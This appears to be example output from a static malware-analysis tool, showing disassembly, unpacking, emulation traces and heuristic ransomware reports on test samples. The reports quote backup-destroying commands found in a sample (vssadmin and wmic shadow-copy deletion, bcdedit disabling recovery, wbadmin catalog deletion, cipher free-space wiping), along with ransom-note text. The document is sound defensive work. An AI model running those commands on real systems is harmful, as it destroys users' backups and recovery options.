loc_140004139:
  0x140004139  b90b020000               mov ecx, 0x20b
  0x14000413e  66394818                 cmp [rax+0x18], cx
  0x140004142  75d8                     jne short 0x000000014000411c
loc_140004144:
  0x140004144  33db                     xor ebx, ebx
  0x140004146  83b8840000000e           cmp dword ptr [rax+0x84], 0xe
  0x14000414d  7609                     jbe short 0x0000000140004158
loc_14000414f:
  0x14000414f  3998f8000000             cmp [rax+0xf8], ebx
  0x140004155  0f95c3                   setne bl
loc_140004158:
  0x140004158  895c2440                 mov [rsp+0x40], ebx
  0x14000415c  e89f160000               call 0x0000000140005800   ; sub_140005800
  0x140004161  85c0                     test eax, eax
  0x140004163  7522                     jne short 0x0000000140004187
loc_140004165:
  0x140004165  833d7412010002           cmp dword ptr [0x1400153e0], 2
```

### B: `don t64.exe functions`

```text
0x0140001000  sub_140001000                   3 blocks     26 insns
0x0140001074  sub_140001074                   3 blocks     26 insns
0x01400010e8  sub_1400010e8                   4 blocks     30 insns
0x0140001150  sub_140001150                  12 blocks    156 insns
0x0140001394  sub_140001394                  12 blocks     64 insns
0x0140001480  sub_140001480                   6 blocks     18 insns
0x01400014cc  sub_1400014cc                   5 blocks     21 insns
0x0140001514  sub_140001514                   4 blocks     23 insns
0x0140001564  sub_140001564                  28 blocks    121 insns
0x0140001728  sub_140001728                  22 blocks    183 insns
0x0140001a50  sub_140001a50                  31 blocks    148 insns
0x0140001c5c  sub_140001c5c                  32 blocks    234 insns
0x0140001fd8  sub_140001fd8                   1 blocks      3 insns
0x0140002000  sub_140002000                  11 blocks     67 insns
0x0140002020  sub_140002020                  11 blocks     66 insns
0x0140002100  sub_140002100                   6 blocks     27 insns
0x0140002154  sub_140002154                   7 blocks     13 insns
0x0140002174  sub_140002174                   5 blocks     49 insns
0x0140002208  sub_140002208                   5 blocks     19 insns
0x0140002248  sub_140002248                   5 blocks     20 insns
0x014000228c  sub_14000228c                  11 blocks     40 insns
0x0140002330  sub_140002330                  22 blocks     79 insns
0x0140002448  sub_140002448                  18 blocks     48 insns
0x01400024e0  sub_1400024e0                  13 blocks     47 insns
0x0140002598  sub_140002598                   1 blocks      2 insns
0x01400025a0  sub_1400025a0                  17 blocks     61 insns
0x0140002680  sub_140002680                   8 blocks     27 insns
0x01400026a8  sub_1400026a8                   4 blocks     26 insns
0x014000270c  sub_14000270c                   3 blocks     15 insns
0x0140002740  sub_140002740                   5 blocks     22 insns
0x014000278c  sub_14000278c                   4 blocks     12 insns
0x01400027ac  sub_1400027ac                   4 blocks     11 insns
0x01400027c8  sub_1400027c8                  37 blocks    137 insns
0x01400029b4  sub_1400029b4                   3 blocks     20 insns
0x0140002a00  sub_140002a00                   4 blocks     22 insns
0x0140002a08  sub_140002a08                   1 blocks      9 insns
0x0140002a2c  sub_140002a2c                  47 blocks    170 insns
0x0140002c64  sub_140002c64                   9 blocks     49 insns
0x0140002d0c  sub_140002d0c                   1 blocks      8 insns
0x0140002d2c  sub_140002d2c                  18 blocks     92 insns
```

### B: `don t64.exe graph`

```text
function entry_point @ 0x14000427c
  loc_14000427c (4 insns) -> [loc_140004104]
  loc_140004104 (6 insns) -> [loc_140004120, loc_14000411c]
  loc_14000411c (2 insns) -> [loc_140004158]
  loc_140004120 (5 insns) -> [loc_14000411c, loc_140004139]
  loc_140004139 (3 insns) -> [loc_14000411c, loc_140004144]
  loc_140004144 (3 insns) -> [loc_140004158, loc_14000414f]
  loc_14000414f (2 insns) -> [loc_140004158]
  loc_140004158 (4 insns) -> [loc_140004187, loc_140004165]
  loc_140004165 (2 insns) -> [loc_140004173, loc_14000416e]
  loc_14000416e (1 insns) -> [loc_140004173]
  loc_140004173 (4 insns) -> [loc_140004187]
  loc_140004187 (3 insns) -> [loc_1400041b2, loc_140004190]
  loc_140004190 (2 insns) -> [loc_14000419e, loc_140004199]
  loc_140004199 (1 insns) -> [loc_14000419e]
  loc_14000419e (4 insns) -> [loc_1400041b2]
  loc_1400041b2 (5 insns) -> [loc_1400041cb, loc_1400041c1]
  loc_1400041c1 (2 insns) -> [loc_1400041cb]
  loc_1400041cb (7 insns) -> [loc_1400041f7, loc_1400041ed]
  loc_1400041ed (2 insns) -> [loc_1400041f7]
  loc_1400041f7 (3 insns) -> [loc_14000420a, loc_140004200]
  loc_140004200 (2 insns) -> [loc_14000420a]
  loc_14000420a (4 insns) -> [loc_14000421f, loc_140004218]
  loc_140004218 (2 insns) -> [loc_14000421f]
  loc_14000421f (9 insns) -> [loc_140004250, loc_140004249]
  loc_140004249 (2 insns) -> [loc_140004250]
  loc_140004250 (2 insns) -> [loc_14000426e]
  loc_14000426e (5 insns) -> []
```

### B: `don t64.exe pseudo`

```text
// entry_point @ 0x14000427c
void entry_point(void) {
    u64 var_18;
    u32 var_8;
    // stack variables named from the frame layout; args are incoming stack args
    rax = sub_14000af10();
    *(u64*)var_18 = rbx;
    push(rdi);
    eax = 0x5a4d;
    if (*(0x140000000) == ax) goto loc_140004120;
    goto loc_14000411c;
    loc_140004120:
    rax = *(0x14000003c);
    rcx = 0x140000000;
    rax += rcx;
    if (*(rax+0x18) != cx) {
        loc_14000411c:
        ebx = 0;
        goto loc_140004158;
    } else {
        if ((uint)*(u32*)(rax+0x84) > (uint)0xe) {
            /* setne bl */
            goto loc_140004158;
        }
    }
    loc_140004158:
    *(rsp+0x40) = ebx;
    rax = sub_140005800();
    if (eax != 0) goto loc_140004187;
    if (g_u32_1400153e0 != 2) {
        rax = sub_140006f28();
        goto loc_140004173;
    }
    loc_140004173:
    sub_140006cc8(0x1c);
    rax = sub_140006918(0xff);
    loc_140004187:
    if (eax == 0) {
        if (g_u32_1400153e0 != 2) {
            rax = sub_140006f28();
```

### B: `don t64-upx.exe packers`

```text
UPX [packer | high confidence]
    - section name "UPX0"
    - section name "UPX1"
    - file contains marker string "UPX!"
    - DIE sig: EP bytes match 53565755488d35........488dbe........57

stub section analysis:
UPX1 [likely stub/loader]
    - contains the entry point
    - very high entropy 7.90 (compressed or encrypted data)
    - writable+executable
    - unusual section name "UPX1"
UPX0 [likely packed payload]
    - raw size 0 but virtual size 0x18000 (uninitialized, filled at load time)
    - writable+executable
    - unusual section name "UPX0"

decode-key candidates:
(heuristic hints for triage - NOT verified keys)
0x1400227a7 xor eax, 0xffffffff [medium confidence] in-loop
    key 0xff - arithmetic op with constant (may be ordinary code, not a key)

decode preview:
(STATIC preview of heuristic keys - no code executed, keys unverified, output may be garbage)
xor key 0xff on section UPX1 (best string yield - target not resolved) [speculative]
    6 new plausible string(s) - decode target was not resolved, so the section is a guess by string yield - treat as a lead only
    0x140020fa3: _^]\[ZYXWVUTSRQPONMLKJIHGFEDCBA@
    0x14001e272: q\?tDOI0
    0x1400209f9: 'O@PXh1y
    0x14001c23d: ISQH%+e
    0x140019a38: U\Ort5
    0x14001c254: d_E7"a
diec: not found (set its path in the GUI Settings tab, set DON_DIEC, or install Detect It Easy)
```

### B: `don t64-upx.exe unpack`

```text
the rebuilt image re-parses as a PE. t64-upx.exe.unpacked: UPX 13 (NRV2B/LE32) unpacked natively: 38667 -> 133271 bytes, compressed-data checksum OK, decompressed checksum OK, calltrick filter 0x49 undone (1832 calls). Restored 6/6 sections, entry RVA 0x427c, 2 DLL import(s) rebuilt, 164 relocation(s) rebuilt, 10 resource blob(s) rebuilt. The rebuilt PE is structurally valid (imports/relocs restored); Don still never executes it
the decode is all-or-nothing - a block that decodes short is an error, not a partial image

families recognised in this file (detection is not a claim that the payload was recovered):
  UPX          packer     section UPX0             statically extracted
```

### B: `don crypt-iatcall.exe unpack --emu`

```text
verdict: NOT RECOVERED for crypt-iatcall.exe
run: 985 instructions in Don's own emulator, stopped because: returned from entry point (clean exit)
write-then-execute: 17 address(es) where an instruction the run wrote was executed, one entry each in wx_events; this count does not say which stage is the real entry
entry candidate: RVA 0x2000 in section .data (a candidate, not a finding)
  ok: rule 1: the run finished cleanly (returned from entry point (clean exit))
  ok: rule 3: 137 of 512 bytes of the entry section .data differ from the packed file
  FAILED: rule 2: the entry point (RVA 0x2000) is in .data, a resource, relocation or data section, which cannot hold the program's entry
what this is: no original code was recovered. Any file listed below is the stub's memory, kept as evidence.
file: crypt-iatcall.exe.memimage.bin (12800 bytes)
file: crypt-iatcall.exe.memimage.exe (6144 bytes)
emulator notes (facts the run established; they do not change the verdict above):
  crypt-iatcall.exe.memimage.bin (12800 bytes, OEP candidate 0x140002000, RVA 0x2000, 985 steps: returned from entry point (clean exit))
  OEP heuristic: section hop: entry point was in .text, execution continued in .data
  write-then-execute: 17 address(es) where an instruction the run wrote was executed
  where the run spent its 985 steps: .text 964 step(s) (98%) from step 0, .data 17 step(s) (1%) from step 964 - 33 distinct instruction(s) executed
  never executed: .idata
  sections the stub wrote into in the image (149 byte(s) in 2 section(s)): .data 137 of 512 byte(s), .idata 12 of 512 byte(s) - counted from the image after the run against the packed file, not from the run's write log, so this is every byte that differs and not a floor: it is the larger of the two when the write log dropped entries, and the journal's per-section count is the floor
  32-bit exception dispatch, emulated: the handler ran in the interpreter, not in a real Windows dispatcher
  initial thread frame, as modelled (not recovered from the sample):
  thread frame, one line per slot: rsp starts at 0x1ffef8 and the frame runs from there to the top of the thread stack 0x200000; the modelled slots are derived from the image and from documented loader behaviour, never recovered from the sample
  modelled [0x1ffef8] = 0xdead0010 (return address into the thread-start code, from loader behaviour): the entry point is called, not jumped to, so a return address is on the stack at the first instruction and reaching it ends the thread: ReactOS kernel32 BaseProcessStartup calls the start routine and then ExitThread, and Windows Internals describes RtlUserThreadStart calling the start address and then RtlExitUserThread. The value is the emulator's stand-in for that return, not an address read out of the image
  not modelled, left zero [0x1fff00..0x1fff20] (0x20 byte(s)): the home space the first four arguments are passed in - the 64-bit calling convention reserves it for the first four arguments, the caller owns it, and its contents are not defined for this call
  not modelled, left zero [0x1fff20..0x200000] (0xe0 byte(s)): the thread-start frames above the modelled slots - BaseThreadInitThunk, BaseProcessStartup and their caller each leave a frame there, and their contents depend on the Windows version and on how that build's compiler laid those frames out; neither the PE nor documented loader behaviour fixes them, so they stay zero rather than being invented. What a stub looks for in them (the PEB, the process parameters with the command line and environment, the image base) is reachable from the PEB, which is modelled at fs:[0x30] on a 32-bit image and gs:[0x60] on a 64-bit one, with its ProcessParameters built
  not modelled, left zero: the argument registers rcx, rdx, r8 and r9 - the 64-bit entry point takes its arguments in registers, and which register holds what at the thread start is not declared by the PE
  below rsp [0x100000..0x1ffef8]: the rest of the thread stack, zero, which is what a fresh stack page holds on Windows for a slot the loader never filled
  the last API calls before the stop, newest first: kernel32.dll!GetProcAddress(module 0x7feff2000000, "InternetOpenA" stack=[0x7feff1001200,0x0,0x0,0x0,0x0,0x0,0x0,0x0] read=2 cleanup=0 esp_entry=0x1ffef8) -> 0x7ff000001a10 (fake stub); kernel32.dll!LoadLibraryA("wininet.dll" stack=[0x7feff1001200,0x0,0x0,0x0,0x0,0x0,0x0,0x0] read=1 cleanup=0 esp_entry=0x1ffef8) -> handle 0x7feff2000000 (fake); kernel32.dll!VirtualAlloc(addr 0x0, size 0x1000, prot 0x40 stack=[0x7feff1001200,0x0,0x0,0x0,0x0,0x0,0x0,0x0] read=4 cleanup=0 esp_entry=0x1ffef8) -> 0x5000000
  rebuilt crypt-iatcall.exe.rebuilt.exe from the memory image (6144 bytes, entry set to RVA 0x2000): the headers parse - structurally valid and re-parsed, never run
  families recognised in this file: none of the loaded signature rules matched
  acceptance gates on the rebuilt image (0 of 7 failing; each is a finite comparison, not proof the payload runs):
  pass executable bytes: 123 non-zero byte(s) in executable sections
  pass entry RVA: 0x2000 inside an image of 0x5000 byte(s)
  pass entry mapping: entry sits in .data, whose bytes differ from the packed file, so the run wrote over it
  pass imports: 4 function(s) in 2 module(s) written into a new import directory
  pass loader-ready IAT: every slot the stub resolved points at a real import entry
  pass import descriptors: 2 descriptor(s), one per module
  pass machine type: x86-64 (AMD64)
  imports rebuilt in the new image: 4 function(s) in 2 module(s) - every API the stub resolved now points at a real import entry
  re-analysis of the rebuilt image (static, nothing executed):
  static decode of the recovered bytes: nothing further to decode
  rules on the recovered bytes: 1 match(es): dynamic_api_resolution
  capa on the recovered bytes: 3 of 620 rule(s) matched: check for trap flag exception, encrypt data using DES, encrypt data using RC6
  re-analysis of what the stub produced (static, nothing executed):
  static decode of the recovered bytes: nothing further to decode
  rules on the recovered bytes: no match
  capa on the recovered bytes: 3 of 620 rule(s) matched: check for trap flag exception, encrypt data using DES, encrypt data using RC6
```

### B: `don inert-crypto.exe crypto`

```text
  [constant] AES (Rijndael) - AES S-box (encryption table)
  [constant] SHA-256 - SHA-256 round constants k0,k1
  [constant] CRC-32 - CRC-32 polynomial 0xEDB88320 - also used to hash API names in shellcode
  [constant] ChaCha20 / Salsa20 - ChaCha/Salsa sigma constant
  [constant] RC4 (identity table) (.rdata @ 0xfb4f) - 0..255 identity table: RC4 state initialisation (also used by other code, treat as a hint)
```

### B: `don lookalike-locker.exe behavior`

```text
  [process injection / high] classic remote-thread injection
      open a target process, allocate memory in it, write code, start a remote thread - the standard shellcode/DLL injection chain
      - OpenProcess
      - VirtualAllocEx
      - WriteProcessMemory
      - CreateRemoteThread
  [persistence / high] registry Run key autostart
      writes to a ...\CurrentVersion\Run key so Windows starts it on every login
      - RegSetValueExA
  [anti-VM / anti-sandbox / medium] VM and sandbox artifact checks
      references virtualization or analysis-tool names - the sample likely refuses to run (or behaves) under VMs and sandboxes
      - string: vmtoolsd
  [anti-VM / anti-sandbox / medium] CPUID hypervisor fingerprinting
      cpuid with hypervisor leaves reveals VMware/Hyper-V/KVM - a common VM escape check
      - 1 cpuid opcode(s) in executable sections
  [anti-VM / anti-sandbox / low] timing checks
      measures elapsed time to spot emulators (which run too fast or too slow) or to delay execution past the sandbox window
      - 1 rdtsc opcode(s)
  [persistence / medium] run-key persistence
      ATT&CK T1547.001: Run / RunOnce / Startup folder autostart
      - currentversion\run
  [impact / high] inhibit recovery (ransomware step)
      ATT&CK T1490: deletes shadow copies or backups, or disables recovery
      - delete shadows
      - vssadmin
      - bcdedit /set
      - recoveryenabled no
      - wbadmin delete
      - wmic shadowcopy delete
  [impact / high] ransom note words
      ATT&CK T1486: ransom-note wording
      - your files
      - have been encrypted
  [impact / medium] GPU / drive wiper strings
      ATT&CK T1485: free-space wiping or secure delete
      - cipher /w
  [impact / medium] ransomware shape (combined)
      ATT&CK T1486: several independent ransomware traits together (file loop, ransom text, target extensions, recovery deletion, crypto). A shape, not proof of encryptio
      - 2 independent signals
      - crypto present
```

### B: `don lookalike-locker.exe profile`

```text
Behavior and family guess (HEURISTIC - static evidence, a lead not a verdict)

Looks like:
  * ransomware-like: AES only (symmetric; key held or derived on the machine), appends .wncry, drops a ransom note, sabotages recovery [high confidence]
      - string: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to
      - string: vssadmin delete shadows /all /quiet
      - string: .wncry
  * process injector / loader-like [high confidence]
      - imports writeprocessmemory
      - imports createremotethread
      - imports virtualallocex

Family / tool markers:
  * WannaCry-style ransomware [medium confidence]
      - marker string found: .wncry
      - agrees with the behavior class above
  * ransomware note text [medium confidence]
      - marker string found: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to
      - agrees with the behavior class above

What it does:
  - looks for files on disk, encrypts them, and shows or drops a ransom note
  - writes code into another process and starts it there

How it encrypts:
  - AES (Rijndael) constants present in the file (AES S-box (encryption table))
  - AES (Rijndael) constants present in the file (AES inverse S-box (decryption table))
  - SHA-256 constants present in the file (SHA-256 round constants k0,k1)
  - ChaCha20 / Salsa20 constants present in the file (ChaCha/Salsa sigma constant)
  - pattern: AES constants without RSA material - symmetric encryption with a key held or derived locally

Where it writes:
  - path string: C:\temp\payload.dll

Network:
  nothing found

Persistence:
  - string: software\microsoft\windows\currentversion\run
  - imports regsetvalueexa (with an autorun location string)
```

### B: `don lookalike-locker.exe ransom`

```text
Ransomware variant report (HEURISTIC - static evidence, not a verdict)

Variant: AES only (symmetric; key held or derived on the machine), appends .wncry, drops a ransom note, sabotages recovery

Appended extension(s):
  - .wncry
      evidence: string: .wncry

Ransom note:
  - ransom note text
      evidence: string: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to get them back.

Crypto scheme:
  - AES only (symmetric; key held or derived on the machine)
      evidence: AES S-box constants

Recovery sabotage:
  - deletes volume shadow copies (backup sabotage)
      evidence: string: vssadmin delete shadows /all /quiet
  - deletes shadow copies via WMI
      evidence: string: wmic shadowcopy delete
  - disables recovery options via bcdedit
      evidence: string: bcdedit /set {default} recoveryenabled no
  - disables automatic recovery
      evidence: string: bcdedit /set {default} recoveryenabled no
  - deletes the backup catalog
      evidence: string: wbadmin delete catalog -quiet
  - wipes free space after deletion
      evidence: string: cipher /w:c

Targets:
  - document/data file types (.txt)
      evidence: file-type strings present

```

### B: `don lookalike-locker.exe why`

```text
Why Don says what it says about lookalike-locker.exe
sha256 13e16702d484d4126f12ff122217fe4edb4b138df0e8e78932d2faab7f6d8ca1

Known-good: not marked. To mark it: don FILE known-good --add --note "why"

Rules verdict: high (100/100): sum of the weights of matched rules
  +55  process_injection_chain (high)
      classic remote-process injection trio imported together
  +25  persistence_run_key (warn)
      writes to a Run registry key (survives reboot)
      matched: run
  +25  ransomware_language (warn)
      ransom-note phrasing (also appears in jokes/docs - manual review needed)
      matched: r1
  +10  BASE64_table (info)
      Look for Base64 table
      matched: c0
  +10  Chacha_256_constant (info)
      Look for 256-bit key Chacha stream cipher constant
      matched: c0
      matched: split1
      matched: split2
  to stop one rule firing on your files: don FILE known-good --ignore-rule RULE_NAME

API capability score: 33/100 (high): capability present in the imports, not proof of use
  +25  process injection
  +8  registry

Packing verdict: normal (score 1)
  +1: very few imports (5)

Type guess (heuristic):
  ransomware-like: AES only (symmetric; key held or derived on the machine), appends .wncry, drops a ransom note, sabotages recovery [high]
      - string: your files have been encrypted. send 0.05 btc to 1preparedteachingaddressonly to
      - string: vssadmin delete shadows /all /quiet
      - string: .wncry
  process injector / loader-like [high]
      - imports writeprocessmemory
      - imports createremotethread
      - imports virtualallocex
```

### B: `don t64.exe known-good --list`

```text
known-good list: ~/.config/don/known_good.txt
this file: not marked
```

### B: `don t64.exe diedb`

```text
Detect It Easy database (MIT, github.com/horsicq/Detect-It-Easy), run by an embedded JavaScript engine
  entry point (stub on packed files): file offset 0x367c, RVA 0x427c, VA 0x14000427c, section .text
  linker     Microsoft Linker 10.00
    rule: PE/linker_Microsoft_Linker_DOS_stub.7.sg
    - signature ''MZ'90000300000004000000FFFF0000B800000000000000400000000000000000000000000000000000000000000000000000000000000000000000....00000E1FBA0E00B409CD21B8014CC

$'00000000' matched at file offset 0x0
```

### B: `don t64.exe anomalies`

```text
no structural anomalies found
```

### B: `don t64.exe xrefs`

```text
4619 xrefs total (use --to <addr> to filter, --json for all)
most-referenced targets:
    162x  0x140002208  sub_140002208
    160x  0x140004a5c  sub_140004a5c
     61x  0x140003120  sub_140003120
     44x  0x140010138  KERNEL32.dll!DecodePointer
     40x  0x140007808  sub_140007808
     33x  0x140004a7c  sub_140004a7c
     30x  0x140002ec4  sub_140002ec4
     27x  0x14000931f  sub_14000931f
     27x  0x14000ea31  sub_14000ea31
     26x  0x140001074  sub_140001074
     25x  0x140007908  sub_140007908
     23x  0x140010088  KERNEL32.dll!GetLastError
     20x  0x14000228c  sub_14000228c
     16x  0x140007ea0  sub_140007ea0
     15x  0x140002000  sub_140002000
     15x  0x1400057b0  sub_1400057b0
     15x  0x14000727c  sub_14000727c
     15x  0x1400072fc  sub_1400072fc
     15x  0x1400076aa  sub_1400076aa
     15x  0x14000a26b  sub_14000a26b
     14x  0x140010130  KERNEL32.dll!EncodePointer
     14x  0x140006c74  sub_140006c74
     14x  0x14000ecac  sub_14000ecac
     13x  0x140002598  sub_140002598
     13x  0x1400057b5  sub_1400057b5
     13x  0x14000a270  sub_14000a270
     12x  0x140010060  KERNEL32.dll!MultiByteToWideChar
     12x  0x140002e5c  sub_140002e5c
     12x  0x14000307c  sub_14000307c
     12x  0x140006bc2  sub_140006bc2
```

### B: `don t64.exe callgraph`

```text
217 functions, 769 call edges
most-called functions:
     72x  sub_140004a5c
     52x  sub_140003120
     31x  sub_140002208
     30x  sub_140007808
     21x  sub_140007908
     20x  sub_14000228c
     15x  sub_140002ec4
     14x  sub_140002000
     14x  sub_14000727c
     13x  sub_140004a7c
     13x  sub_140007ea0
     11x  sub_140002740
     10x  sub_140003688
     10x  sub_1400072fc
      8x  sub_14000307c
      8x  sub_140006c74
      7x  sub_1400035e0
      7x  sub_140003e34
      7x  sub_1400064b8
      6x  sub_1400024e0
      6x  sub_140002598
      6x  sub_1400026a8
      6x  sub_14000356c
      6x  sub_140004a9c
      6x  sub_1400065a4
      6x  sub_140006628
      6x  sub_140006cc8
      6x  sub_14000a4ac
      6x  sub_14000bda0
      6x  sub_14000be40
```

### B: `don lookalike-locker.exe mitre`

```text
capability score: 33/100 (high)
    +25  process injection
    +8  registry

MITRE ATT&CK techniques suggested by imports (static, capability only):
T1055  Process Injection
    - kernel32.dll!VirtualAllocEx
    - kernel32.dll!VirtualAllocEx
    - kernel32.dll!WriteProcessMemory
T1055.001  Process Injection: Dynamic-link Library Injection
    - kernel32.dll!CreateRemoteThread
T1547.001  Boot or Logon Autostart Execution: Registry Run Keys
    - advapi32.dll!RegSetValueExA
```

### B: `don t64.exe classify`

```text
file paths (1)
    C:\Users\user1\Projects\simple_launcher\dist\t64.pdb
```

### B: `don t64.exe loadconfig`

```text
no load config directory
```

### B: `don t64.exe exceptions`

```text
240 RUNTIME_FUNCTION entries (.pdata):
  0x00001000 - 0x00001072  unwind 0x00012e20
  0x00001074 - 0x000010e6  unwind 0x00012e10
  0x000010e8 - 0x0000114f  unwind 0x00012cb8
  0x00001150 - 0x00001391  unwind 0x00012e40
  0x00001394 - 0x0000147d  unwind 0x00012e30
  0x00001480 - 0x000014c9  unwind 0x00012edc
  0x000014cc - 0x0000150d  unwind 0x00012880
  0x00001514 - 0x00001562  unwind 0x000124a8
  0x00001564 - 0x00001728  unwind 0x00012e74
  0x00001728 - 0x00001a4f  unwind 0x00012e90
  0x00001a50 - 0x00001c5c  unwind 0x00012e5c
  0x00001c5c - 0x00001fd8  unwind 0x00012eb4
  0x00001fd8 - 0x00001fe2  unwind 0x00012edc
  0x00002000 - 0x0000201f  unwind 0x00012350
  0x00002020 - 0x000020fd  unwind 0x00012354
  0x00002100 - 0x00002153  unwind 0x00012880
  0x00002174 - 0x00002205  unwind 0x00012390
  0x00002208 - 0x00002245  unwind 0x00012480
  0x00002248 - 0x00002289  unwind 0x00012880
  0x0000228c - 0x0000232d  unwind 0x00012880
  0x00002330 - 0x00002446  unwind 0x000123b4
  0x00002448 - 0x000024e0  unwind 0x00012edc
  0x000024e0 - 0x00002596  unwind 0x00012cb8
  0x000025a0 - 0x00002680  unwind 0x00012880
  0x00002680 - 0x000026a7  unwind 0x00012edc
  0x000026a8 - 0x0000270b  unwind 0x00012880
  0x0000270c - 0x0000273d  unwind 0x00012880
  0x000027c8 - 0x000029b3  unwind 0x000123cc
  0x000029b4 - 0x000029ff  unwind 0x000123f4
  0x00002a08 - 0x00002a2a  unwind 0x00012400
  0x00002a2c - 0x00002c63  unwind 0x00012408
  0x00002c64 - 0x00002d0b  unwind 0x00012420
  0x00002d0c - 0x00002d29  unwind 0x00012450
  0x00002d2c - 0x00002e5a  unwind 0x00012458
  0x00002e5c - 0x00002ec2  unwind 0x00012480
  0x00002ec4 - 0x00002eea  unwind 0x00012edc
  0x00002ef4 - 0x0000303f  unwind 0x00012488
  0x00003040 - 0x0000307b  unwind 0x000124a8
  0x0000307c - 0x000030ad  unwind 0x00012edc
```

### B: `don t64.exe switches`

```text
no jump tables found (direct switch lowering, or tables not referenced via rip-relative reads)
```

### B: `don t64.exe deadcode`

```text
executable bytes: 61440 total, 60127 covered by discovered functions (2.1% uncovered)
4 uncovered region(s) (>= 24 bytes, not padding):
  0x00001fe2-0x00002000       30 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x00004ae2-0x00004b00       30 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x0000cdf8-0x0000ce10       24 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
  0x0000ced7-0x0000cef0       25 bytes  [.text]  no discovered function covers this range (dead code, or reached only indirectly)
```

### B: `don t64.exe emulate`

```text
emulation stopped: unsupported instruction - coverage limit: write to unmapped 0xb5f189140000000 at 0x14000d371 (`mov [rbx],rax`)
30903 instructions executed, 122 API calls observed
1 write-then-execute events - in-memory unpacking/decoding observed
coverage limits hit (unstubbed APIs or unsupported instructions); trace may be partial

API trace (122):
  [12] kernel32.dll!GetSystemTimeAsFileTime() -> (fixed fake time 2026-01-01)
  [15] kernel32.dll!GetCurrentProcessId() -> 1337
  [19] kernel32.dll!GetCurrentThreadId() -> 1338
  [28] kernel32.dll!QueryPerformanceCounter() -> 1 (fake counter)
  [72] kernel32.dll!HeapCreate() -> 0x1010 (fake heap)
  [750] kernel32.dll!GetCurrentThreadId() -> 1338
  [784] kernel32.dll!GetStartupInfoW() -> (zeroed fake STARTUPINFO)
  [1297] kernel32.dll!GetFileType(h 0x1020) -> 2 (char device)
  [1338] kernel32.dll!GetFileType(h 0x1030) -> 2 (char device)
  [1379] kernel32.dll!GetFileType(h 0x1040) -> 2 (char device)
  [1427] kernel32.dll!GetEnvironmentStringsW() -> (fake environment block)
  [1626] kernel32.dll!WideCharToMultiByte(61 chars) -> 61
  [1695] kernel32.dll!WideCharToMultiByte(61 chars) -> 61
  [1741] kernel32.dll!GetLastError() -> 0
  [1968] kernel32.dll!GetCurrentThreadId() -> 1338
  [2000] kernel32.dll!GetLastError() -> 0
  [2227] kernel32.dll!GetCurrentThreadId() -> 1338
  [2309] kernel32.dll!GetLastError() -> 0
  [2536] kernel32.dll!GetCurrentThreadId() -> 1338
  [2900] kernel32.dll!GetLastError() -> 0
  [3127] kernel32.dll!GetCurrentThreadId() -> 1338
  [4709] kernel32.dll!GetLastError() -> 0
  [4936] kernel32.dll!GetCurrentThreadId() -> 1338
  [5014] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [5180] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [5258] kernel32.dll!GetLastError() -> 0
  [5485] kernel32.dll!GetCurrentThreadId() -> 1338
  [7119] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [7169] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [7253] kernel32.dll!GetLastError() -> 0
  [7480] kernel32.dll!GetCurrentThreadId() -> 1338
  [9114] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [9164] kernel32.dll!MultiByteToWideChar(256 bytes) -> 256
  [15838] kernel32.dll!GetModuleFileNameA(buf 0x140016270) -> "C:\Users\Sandbox\AppData\Local\Temp\sample.exe"
```

### B: `don lookalike-locker.exe rules`

```text
verdict: high (heuristic weight 100/100 - rule hits are byte/import matches, not behavior proof)
MATCH [high] process_injection_chain  (55 weight)
       classic remote-process injection trio imported together
MATCH [warn] persistence_run_key  (25 weight)
       writes to a Run registry key (survives reboot)
       matched string ids: $run
MATCH [warn] ransomware_language  (25 weight)
       ransom-note phrasing (also appears in jokes/docs - manual review needed)
       matched string ids: $r1
MATCH [info] BASE64_table  (10 weight, by _pusher_)
       Look for Base64 table
       matched string ids: $c0
MATCH [info] Chacha_256_constant  (10 weight, by spelissier)
       Look for 256-bit key Chacha stream cipher constant
       matched string ids: $c0, $split1, $split2
```

### B: `don t64.exe diff t64-upx.exe`

```text
A: t64.exe (108032 bytes)
B: t64-upx.exe (62464 bytes)
timestamp: 2022-08-06 06:41:05 UTC -> 2022-08-06 06:41:05 UTC (forgeable)
verdict: normal (0) -> likely packed (16)
sections:
  + UPX0
  + UPX1
  - .data
  - .pdata
  - .rdata
  - .reloc
  - .text
sections with changed bytes (same name, different SHA-256):
  ~ .rsrc
imports:
  + kernel32.dll!LoadLibraryA
  + kernel32.dll!VirtualProtect
  - kernel32.dll!AssignProcessToJobObject
  - kernel32.dll!CloseHandle
  - kernel32.dll!CompareStringW
  - kernel32.dll!CreateFileW
  - kernel32.dll!CreateJobObjectA
  - kernel32.dll!CreateProcessW
  - kernel32.dll!DecodePointer
  - kernel32.dll!DeleteCriticalSection
  - kernel32.dll!EncodePointer
  - kernel32.dll!EnterCriticalSection
  - kernel32.dll!FlsAlloc
  - kernel32.dll!FlsFree
  - kernel32.dll!FlsGetValue
  - kernel32.dll!FlsSetValue
  - kernel32.dll!FlushFileBuffers
  - kernel32.dll!FormatMessageW
  - kernel32.dll!FreeEnvironmentStringsW
  - kernel32.dll!GetACP
  - kernel32.dll!GetCPInfo
  - kernel32.dll!GetCommandLineA
  - kernel32.dll!GetCommandLineW
  - kernel32.dll!GetConsoleCP
  - kernel32.dll!GetConsoleMode
```

### B: `don t64.exe xstrings`

```text
no single-byte-XOR encrypted string regions found
```

### B: `don corpus batch`

```text
{"capability_score":90,"file":"corpus/a.js","md5":"1227cfaacb64facc8580e855e854e86c","packers":[],"payloads":6,"sha256":"99958010c1bdbdbf66132337fd210860cf4600801005
{"capability_score":44,"file":"corpus/dl.ps1","md5":"4fe2057ff4f6b221782b62be50f7c8e5","packers":[],"payloads":7,"sha256":"e9450c3db8079659438ac512b1955d1ed6e611ca44
{"capability_score":15,"digest_matches":null,"domains":0,"file":"corpus/go32-hello-upx.exe","imports":4,"ips":0,"md5":"a5d400fea1bc52ec9f51492ae343c686","packers":["
{"capability_score":5,"digest_matches":null,"domains":3,"file":"corpus/go32-hello.exe","imports":45,"ips":0,"md5":"6dba810fb8f86536cebb6c89c143d63c","packers":["Go",
